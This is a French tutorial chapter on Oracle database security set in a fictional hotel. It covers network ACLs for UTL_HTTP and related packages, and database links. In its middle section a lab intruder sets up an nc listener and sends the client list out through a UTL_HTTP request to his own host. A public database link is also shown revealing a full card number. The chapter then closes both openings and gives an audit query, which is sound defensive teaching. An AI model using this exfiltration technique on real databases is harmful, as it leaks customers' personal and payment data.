## Qui la base appelle-t-elle ?

Depuis deux chapitres, nous surveillons ceux qui *entrent*. Le listener choisit ses appelants, et les conversations sont chiffrées. Mais un téléphone fonctionne dans les deux sens. Et si c'était la base qui appelait dehors ?

L'idée paraît étrange : une base répond à des questions, elle ne passe pas de coups de fil. Et pourtant, Oracle sait très bien le faire. Il sait lire une page web, envoyer un courriel, interroger une autre base. Pour un développeur, c'est pratique. Pour un voleur, c'est **une porte de sortie**.

Pensez à un cambrioleur qui serait entré dans l'hôtel. Il a trouvé les cartes. Il lui reste un problème : les faire sortir. Le hall est surveillé, les valises sont fouillées… mais il y a un téléphone sur le bureau, et personne n'écoute.

### Le téléphone sur le bureau

Ce téléphone, ce sont quelques packages livrés avec la base :

| Package | Ce qu'il sait faire |
|---|---|
| `UTL_HTTP` | demander une page web |
| `UTL_SMTP` | envoyer un courriel |
| `UTL_TCP` | parler à n'importe quel port |
| `UTL_INADDR` | trouver l'adresse d'une machine |

Et qui a le droit de décrocher ? Vous connaissez la vue :

```sqlplus
SQL> COLUMN table_name FORMAT a12
SQL> COLUMN grantee FORMAT a10
SQL> SELECT table_name, grantee, privilege FROM dba_tab_privs
  2  WHERE table_name IN ('UTL_HTTP', 'UTL_SMTP', 'UTL_TCP', 'UTL_INADDR')
  3  AND grantee = 'PUBLIC' ORDER BY 1;

TABLE_NAME   GRANTEE    PRIVILEGE
------------ ---------- ----------------------------------------
UTL_HTTP     PUBLIC     EXECUTE
UTL_INADDR   PUBLIC     EXECUTE
UTL_SMTP     PUBLIC     EXECUTE
UTL_TCP      PUBLIC     EXECUTE
```

`PUBLIC`. Tout le monde. Karim à la réception, Lucie à la comptabilité, l'application… Essayons donc avec le compte de Karim. La fonction `UTL_HTTP.REQUEST` prend une adresse web et rend le début de la page. Demandons à la base d'appeler une machine que nous connaissons trop bien, celle de la chambre 104 :

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT utl_http.request('http://192.168.60.66:8080/') FROM dual;
SELECT utl_http.request('http://192.168.60.66:8080/') FROM dual
       *
ERROR at line 1:
ORA-29273: HTTP request failed
ORA-06512: at "SYS.UTL_HTTP", line 1530
ORA-24247: network access denied by access control list (ACL)
ORA-06512: at "SYS.UTL_HTTP", line 380
ORA-06512: at "SYS.UTL_HTTP", line 1470
ORA-06512: at line 1
```

`ORA-24247: network access denied by access control list (ACL)`. Refusé ! Lisez la pile de bas en haut : `UTL_HTTP` a voulu ouvrir la ligne, et *quelque chose* a dit non.

::: question
**Il a pourtant le droit d'exécuter le package…**

Oui, et c'est tout l'intérêt. Depuis la 11g, il faut **deux** autorisations : le droit d'utiliser le téléphone (`EXECUTE` sur le package), et le droit d'appeler **ce numéro-là**. La seconde liste s'appelle une **ACL réseau** (*access control list*, « liste de contrôle d'accès »). Elle est presque vide au départ, et c'est très bien ainsi.
:::

Regardons-la :

```sqlplus
SQL> SET LINESIZE 100
SQL> COLUMN host FORMAT a14
SQL> COLUMN privilege FORMAT a10
SQL> COLUMN principal FORMAT a18
SQL> SELECT host, lower_port, privilege, principal, grant_type
  2  FROM dba_host_aces ORDER BY 1, 4;

HOST           LOWER_PORT PRIVILEGE  PRINCIPAL          GRANT
-------------- ---------- ---------- ------------------ -----
*                         RESOLVE    GGSYS              GRANT
*                         RESOLVE    GSMADMIN_INTERNAL  GRANT
localhost                 RESOLVE    ORACLE_OCM         GRANT
```

Chaque ligne se lit comme une phrase : *« `GSMADMIN_INTERNAL` a le droit (`GRANT`) de `RESOLVE` sur la machine `*` »*. `RESOLVE` permet seulement de demander l'adresse d'un nom, et l'étoile veut dire « toutes les machines ». Ces trois comptes appartiennent à Oracle et sont verrouillés. Personne d'autre n'est sur la liste.

Une ligne de cette liste s'appelle une **ACE** (*access control entry*). Retenez le nom de la vue : `DBA_HOST_ACES`. C'est l'annuaire des sorties.

### Une demande raisonnable, une réponse déraisonnable

Mme Sapin a une idée : afficher la météo sur l'écran de l'accueil. Le serveur de l'application en publie justement une petite page :

```console
root@srv-appli:~# systemctl start nginx
root@srv-appli:~# echo 'Soleil, -4 degres, neige fraiche' > /var/www/html/meteo.txt
root@srv-appli:~# curl -s http://srv-appli/meteo.txt
Soleil, -4 degres, neige fraiche
```

Il suffit que la base aille la lire. Bruno s'en occupe. Il essaie, obtient `ORA-24247`, copie le message dans un moteur de recherche, et trouve en trente secondes une réponse très appréciée :

```sqlplus
SQL> BEGIN
  2    DBMS_NETWORK_ACL_ADMIN.APPEND_HOST_ACE(
  3      host => '*',
  4      ace  => xs$ace_type(privilege_list => xs$name_list('http'),
  5                          principal_name => 'PUBLIC',
  6                          principal_type => xs_acl.ptype_db));
  7  END;
  8  /

PL/SQL procedure successfully completed.
```

Traduisons ce bloc, il est important :

- `APPEND_HOST_ACE` : ajoute une ligne à la liste ;
- `host => '*'` : pour toutes les machines du monde ;
- `privilege_list => xs$name_list('http')` : le droit de faire du web ;
- `principal_name => 'PUBLIC'` : pour tous les comptes.

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT utl_http.request('http://srv-appli/meteo.txt') AS meteo FROM dual;

METEO
--------------------------------------------------------------------------------
Soleil, -4 degres, neige fraiche
```

La météo s'affiche. Ticket fermé !

### Ce qui sort avec la météo

Le soir même, dans la chambre 104. Notre visiteur a regardé Karim taper son mot de passe, par-dessus le comptoir. Il ne peut pas joindre la base depuis son portable, le chapitre 37 y veille. Mais il a deux minutes devant le poste de la réception.

Avant de descendre, il a ouvert un port sur son portable. La commande `nc` écoute, et range dans un fichier tout ce qu'elle reçoit :

```console
user@pc-visiteur:~$ nc -l -p 8080 > butin.txt &
[1] 64
```

Puis, au comptoir, sous le compte de Karim, il tape **une seule requête** :

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT utl_http.request('http://192.168.60.66:8080/?' || LISTAGG(REPLACE(nom, ' ', '+'), ',')) AS r
  2  FROM hotel.clients_reception;
SELECT utl_http.request('http://192.168.60.66:8080/?' || LISTAGG(REPLACE(nom, ' ', '+'), ',')) AS r
       *
ERROR at line 1:
ORA-29273: HTTP request failed
ORA-06512: at "SYS.UTL_HTTP", line 1530
ORA-29276: transfer timeout
ORA-06512: at "SYS.UTL_HTTP", line 651
ORA-06512: at "SYS.UTL_HTTP", line 1472
ORA-06512: at line 1
```

Regardez bien l'adresse demandée. Après le point d'interrogation, une page web accepte des paramètres : c'est ainsi que votre navigateur envoie un formulaire. Ici, le « paramètre » est la liste des clients, que `LISTAGG` a collée en une seule ligne. La base n'a rien *reçu* d'utile ; elle a **envoyé**.

Après une minute d'attente, une erreur : `transfer timeout`. Le portable de la chambre 104 n'a rien répondu, il n'est pas un vrai site web. Peu importe : la lettre est postée. Sur le portable de la chambre 104 :

```console
user@pc-visiteur:~$ head -n 1 butin.txt
GET /?Anne+Dupin,Paul+Roche,Ines+Moreau,Marc+Lefort,Sofia+Rossi,Jean+Petit,Lea+Simon HTTP/1.1
[1]+  Done                    nc -l -p 8080 > butin.txt
```

`GET /?` suivi de tous les noms. La base elle-même les a livrés, en passant devant le listener, le chiffrement et la liste des invités, qui surveillent tous l'**entrée**.

::: warning
**Le chiffrement du chapitre 38 n'y change rien.** Il protège les conversations Oracle Net. `UTL_HTTP` parle le langage du web, et `http://` est en clair.
:::

### Refermer

Comment aurions-nous trouvé cette porte ? En lisant l'annuaire :

```sqlplus
SQL> SET LINESIZE 100
SQL> COLUMN host FORMAT a14
SQL> COLUMN privilege FORMAT a10
SQL> COLUMN principal FORMAT a18
SQL> SELECT host, lower_port, privilege, principal, grant_type
  2  FROM dba_host_aces ORDER BY 1, 4;

HOST           LOWER_PORT PRIVILEGE  PRINCIPAL          GRANT
-------------- ---------- ---------- ------------------ -----
*                         RESOLVE    GGSYS              GRANT
*                         RESOLVE    GSMADMIN_INTERNAL  GRANT
*                         HTTP       PUBLIC             GRANT
localhost                 RESOLVE    ORACLE_OCM         GRANT
```

`*`, `HTTP`, `PUBLIC`. Ces trois mots sur une même ligne doivent vous faire lever de votre chaise. Pour retirer une ligne, on répète exactement ce qui l'a créée, avec `REMOVE_HOST_ACE` :

```sqlplus
SQL> BEGIN
  2    DBMS_NETWORK_ACL_ADMIN.REMOVE_HOST_ACE(
  3      host => '*',
  4      ace  => xs$ace_type(privilege_list => xs$name_list('http'),
  5                          principal_name => 'PUBLIC',
  6                          principal_type => xs_acl.ptype_db),
  7      remove_empty_acl => TRUE);
  8  END;
  9  /

PL/SQL procedure successfully completed.
```

`remove_empty_acl` fait le ménage si la liste devient vide. Vérifions que le téléphone ne marche plus :

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT utl_http.request('http://192.168.60.66:8080/') FROM dual;
SELECT utl_http.request('http://192.168.60.66:8080/') FROM dual
       *
ERROR at line 1:
ORA-29273: HTTP request failed
ORA-06512: at "SYS.UTL_HTTP", line 1530
ORA-24247: network access denied by access control list (ACL)
ORA-06512: at "SYS.UTL_HTTP", line 380
ORA-06512: at "SYS.UTL_HTTP", line 1470
ORA-06512: at line 1
```

### La réponse juste

Il nous faut toujours la météo. Posons les bonnes questions, celles du moindre privilège (chapitre 29) : **qui**, **vers où**, **par quel port** ?

- vers où ? `srv-appli`, et rien d'autre ;
- quel port ? 80, celui du web ;
- qui ? Surtout pas Karim. Il veut un bulletin météo, pas un téléphone.

Vous connaissez la recette : une fonction qui appartient à `HOTEL`, avec les droits du créateur. Karim aura le droit d'appeler la fonction ; seule la fonction aura le droit d'appeler dehors.

```sqlplus
SQL> BEGIN
  2    DBMS_NETWORK_ACL_ADMIN.APPEND_HOST_ACE(
  3      host => 'srv-appli',
  4      lower_port => 80,
  5      upper_port => 80,
  6      ace  => xs$ace_type(privilege_list => xs$name_list('http'),
  7                          principal_name => 'HOTEL',
  8                          principal_type => xs_acl.ptype_db));
  9  END;
 10  /

PL/SQL procedure successfully completed.

SQL> CREATE FUNCTION hotel.meteo RETURN VARCHAR2 IS
  2  BEGIN
  3    RETURN utl_http.request('http://srv-appli/meteo.txt');
  4  END;
  5  /

Function created.

SQL> GRANT EXECUTE ON hotel.meteo TO reception;

Grant succeeded.
```

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT hotel.meteo FROM dual;

METEO
--------------------------------------------------------------------------------
Soleil, -4 degres, neige fraiche

SQL> SELECT utl_http.request('http://srv-appli/meteo.txt') FROM dual;
SELECT utl_http.request('http://srv-appli/meteo.txt') FROM dual
       *
ERROR at line 1:
ORA-29273: HTTP request failed
ORA-06512: at "SYS.UTL_HTTP", line 1530
ORA-24247: network access denied by access control list (ACL)
ORA-06512: at "SYS.UTL_HTTP", line 380
ORA-06512: at "SYS.UTL_HTTP", line 1470
ORA-06512: at line 1
```

La fonction rend la météo. Karim, lui, ne peut toujours pas décrocher le téléphone lui-même, même vers la bonne machine. Et comme l'adresse est écrite *dans* la fonction, il n'a rien à y glisser.

::: remember
Une ACE se règle comme une ceinture : **une machine, un port, un compte**. Si l'un des trois est « tout », vous n'avez pas fini.
:::

::: info
**Quelques règles de lecture**

- La machine est comparée **telle qu'elle est écrite** dans l'adresse. Une ACE sur `srv-appli` ne vaut pas pour `192.168.60.20`, qui est pourtant la même machine.
- On peut écrire `*.exemple.fr`, ou `192.168.60.*` pour un début d'adresse.
- Le privilège `http` ne vaut que pour `UTL_HTTP`. `connect` est plus large : il ouvre aussi `UTL_TCP` et `UTL_SMTP`. `resolve` permet seulement de traduire un nom.
- S'il existe plusieurs lignes pour la même machine, la **première** qui vous concerne décide.
- `SYS` n'est soumis à aucune ACL. Encore une raison de ne pas travailler en `SYS`.
:::

### L'autre téléphone : les liens de base

Une base Oracle peut aussi en appeler une autre, grâce à un **lien de base de données** (*database link*). C'est un objet qui contient une adresse, un compte et un mot de passe. On l'utilise avec une arobase : `SELECT … FROM table@lien`.

L'hôtel n'a qu'une base ? Peu importe, un lien peut aussi pointer vers elle-même, et cela suffit pour comprendre. Un jour de grande fatigue, Bruno a voulu que « tout le monde puisse voir les chiffres de la direction » :

```sqlplus
SQL> CREATE PUBLIC DATABASE LINK direction
  2    CONNECT TO odile IDENTIFIED BY "trois sapins dans la brume"
  3    USING 'srv-ora:1521/ORCL';

Database link created.
```

`PUBLIC` : le lien est visible par tous. `CONNECT TO odile IDENTIFIED BY …` : celui qui emprunte le lien **devient Mme Sapin** en arrivant. Au comptoir :

```sqlplus
SQL> CONNECT karim/"Neige-Bleue-26"
Connected.
SQL> SELECT nom, carte FROM hotel.clients_reception WHERE client_id = 1;

NOM                  CARTE
-------------------- -------------------
Anne Dupin           ****-****-****-7890

SQL> SELECT nom, carte FROM hotel.clients@direction WHERE client_id = 1;

NOM                  CARTE
-------------------- -------------------
Anne Dupin           4970-1012-3456-7890
```

La première requête, sans lien, donne ce que Karim doit voir : la carte masquée du chapitre 33. La seconde ajoute `@direction`… et montre le numéro complet. Pas de mot de passe demandé, pas d'erreur. Toutes les protections de la partie 5 ont fonctionné à la perfection : elles ont reconnu Mme Sapin.

::: question
**Et l'ACL réseau ?**

Elle ne regarde pas les liens. Un lien parle Oracle Net, comme un client ordinaire. Ce sont donc les réglages des chapitres 37 et 38 qui le concernent, et surtout **ce que le lien contient**.
:::

Dressons la liste des liens :

```sqlplus
SQL> SET LINESIZE 100
SQL> COLUMN owner FORMAT a8
SQL> COLUMN db_link FORMAT a12
SQL> COLUMN username FORMAT a10
SQL> COLUMN host FORMAT a18
SQL> SELECT owner, db_link, username, host FROM dba_db_links;

OWNER    DB_LINK      USERNAME   HOST
-------- ------------ ---------- ------------------
PUBLIC   DIRECTION    ODILE      srv-ora:1521/ORCL
```

Sur une base fabriquée avec les modèles d'Oracle, vous verrez parfois aussi `SYS_HUB`, un lien livré avec elle, sans compte ni mot de passe. Notre ligne, elle, se lit d'un coup d'œil : propriétaire `PUBLIC`, compte `ODILE`. C'est la signature d'un lien dangereux. Le mot de passe n'apparaît pas, il est rangé chiffré ; mais à quoi bon le lire, puisque le lien s'en sert pour vous ?

```sqlplus
SQL> DROP PUBLIC DATABASE LINK direction;

Database link dropped.
```

Et si un jour vous avez vraiment besoin d'un lien :

- **jamais `PUBLIC`** ; un lien privé, au compte qui en a l'usage ;
- un compte d'arrivée créé pour cela, avec les droits minimaux de l'autre côté, et jamais celui d'une personne ;
- demandez-vous toujours qui entre quand la *première* base est compromise : un lien est un couloir entre deux maisons.

Reste à savoir qui peut en créer :

```sqlplus
SQL> COLUMN grantee FORMAT a24
SQL> COLUMN privilege FORMAT a30
SQL> SELECT grantee, privilege FROM dba_sys_privs
  2  WHERE privilege LIKE 'CREATE%DATABASE LINK' ORDER BY 2, 1;

GRANTEE                  PRIVILEGE
------------------------ ------------------------------
DBA                      CREATE DATABASE LINK
GGSYS                    CREATE DATABASE LINK
GSMADMIN_INTERNAL        CREATE DATABASE LINK
IMP_FULL_DATABASE        CREATE DATABASE LINK
RECOVERY_CATALOG_OWNER   CREATE DATABASE LINK
SYS                      CREATE DATABASE LINK
DBA                      CREATE PUBLIC DATABASE LINK
IMP_FULL_DATABASE        CREATE PUBLIC DATABASE LINK
SYS                      CREATE PUBLIC DATABASE LINK

9 rows selected.
```

### À vous de jouer

1. Lucie aimerait que la fonction `hotel.meteo` marche aussi pour la comptabilité. Que faut-il lui donner : une ACE, ou autre chose ? Faites-le, et prouvez-le.
2. Écrivez la requête de surveillance qui montre **toutes les portes de sortie anormales** : les ACE qui ne concernent pas un compte d'Oracle, et les liens qui contiennent un mot de passe. Que doit-elle répondre aujourd'hui ?
3. Bruno revient : « l'adresse du serveur météo va changer tous les mois, mets donc l'étoile ». Que lui répondez-vous ?

#### Correction

**1.** Surtout pas d'ACE : elle ouvrirait la ligne à Lucie. Il lui faut seulement le droit d'exécuter la fonction :

```sqlplus
SQL> GRANT EXECUTE ON hotel.meteo TO comptabilite;

Grant succeeded.

SQL> CONNECT lucie/"Renne-Rouge-26"
Connected.
SQL> SELECT hotel.meteo FROM dual;

METEO
--------------------------------------------------------------------------------
Soleil, -4 degres, neige fraiche

SQL> SELECT COUNT(*) FROM user_host_aces;

  COUNT(*)
----------
         0
```

**2.** Les comptes livrés par Oracle portent `Y` dans la colonne `ORACLE_MAINTAINED`. On garde tout le reste, y compris `PUBLIC`, qui n'est pas un compte :

```sqlplus
SQL> CONNECT / as sysdba
Connected.
SQL> COLUMN qui FORMAT a14
SQL> COLUMN ou FORMAT a24
SQL> COLUMN quoi FORMAT a10
SQL> SELECT principal AS qui, host || ':' || lower_port AS ou, privilege AS quoi
  2  FROM dba_host_aces
  3  WHERE principal NOT IN (SELECT username FROM dba_users WHERE oracle_maintained = 'Y')
  4  UNION ALL
  5  SELECT owner, db_link, 'LIEN' FROM dba_db_links WHERE username IS NOT NULL;

QUI            OU                       QUOI
-------------- ------------------------ ----------
HOTEL          srv-appli:80             HTTP
```

Une seule ligne : la nôtre, étroite et voulue. Gardez cette requête précieusement : le jour où elle en montrera deux, vous saurez.

**3.** « Non, mais merci d'avoir demandé avant. » Une ACE porte un **nom** de machine : si le serveur déménage, on change l'adresse derrière le nom, et la règle ne bouge pas. Et si c'est le nom qui change, une ligne à remplacer une fois par mois coûte moins cher qu'une liste de clients.

### En résumé

- `UTL_HTTP`, `UTL_SMTP`, `UTL_TCP` et `UTL_INADDR` permettent à la base d'appeler dehors, et tout le monde peut les exécuter ;
- l'**ACL réseau** est le vrai verrou : sans ACE, on lit `ORA-24247` ;
- une adresse web suffit à faire sortir des données : l'erreur éventuelle arrive **après** l'envoi ;
- une bonne ACE nomme une machine, un port et un compte ; jamais `*` pour `PUBLIC` ;
- on donne l'ACE à une fonction du propriétaire, et la fonction aux personnes ;
- un **lien de base** fait de vous quelqu'un d'autre ; un lien `PUBLIC` avec un mot de passe annule tous vos droits.

| Vous cherchez… | Regardez… |
|---|---|
| qui peut appeler dehors | `DBA_HOST_ACES` |
| ce que je peux appeler, moi | `USER_HOST_ACES` |
| qui peut utiliser ces packages | `DBA_TAB_PRIVS`, `UTL_%` |
| les liens et leurs comptes | `DBA_DB_LINKS` |
| qui peut créer un lien | `DBA_SYS_PRIVS`, `%DATABASE LINK` |
